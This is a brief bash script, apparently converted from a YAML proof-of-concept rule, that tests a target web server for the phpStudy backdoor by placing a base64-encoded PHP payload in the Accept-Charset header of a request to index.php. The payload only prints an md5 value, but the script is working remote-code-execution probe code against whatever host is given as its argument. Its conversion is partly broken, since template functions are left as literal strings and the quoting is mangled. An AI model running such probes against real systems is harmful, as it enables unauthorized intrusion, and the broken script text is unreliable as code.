#!/bin/bash
# Converted from pocs\phpstudy-backdoor-rce.yml

r="randomLowercase(6)"
payload="base64("printf(md5('" + r + "'));")"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php" "Accept-Charset:$payload" "Accept-Encoding:gzip,deflate"
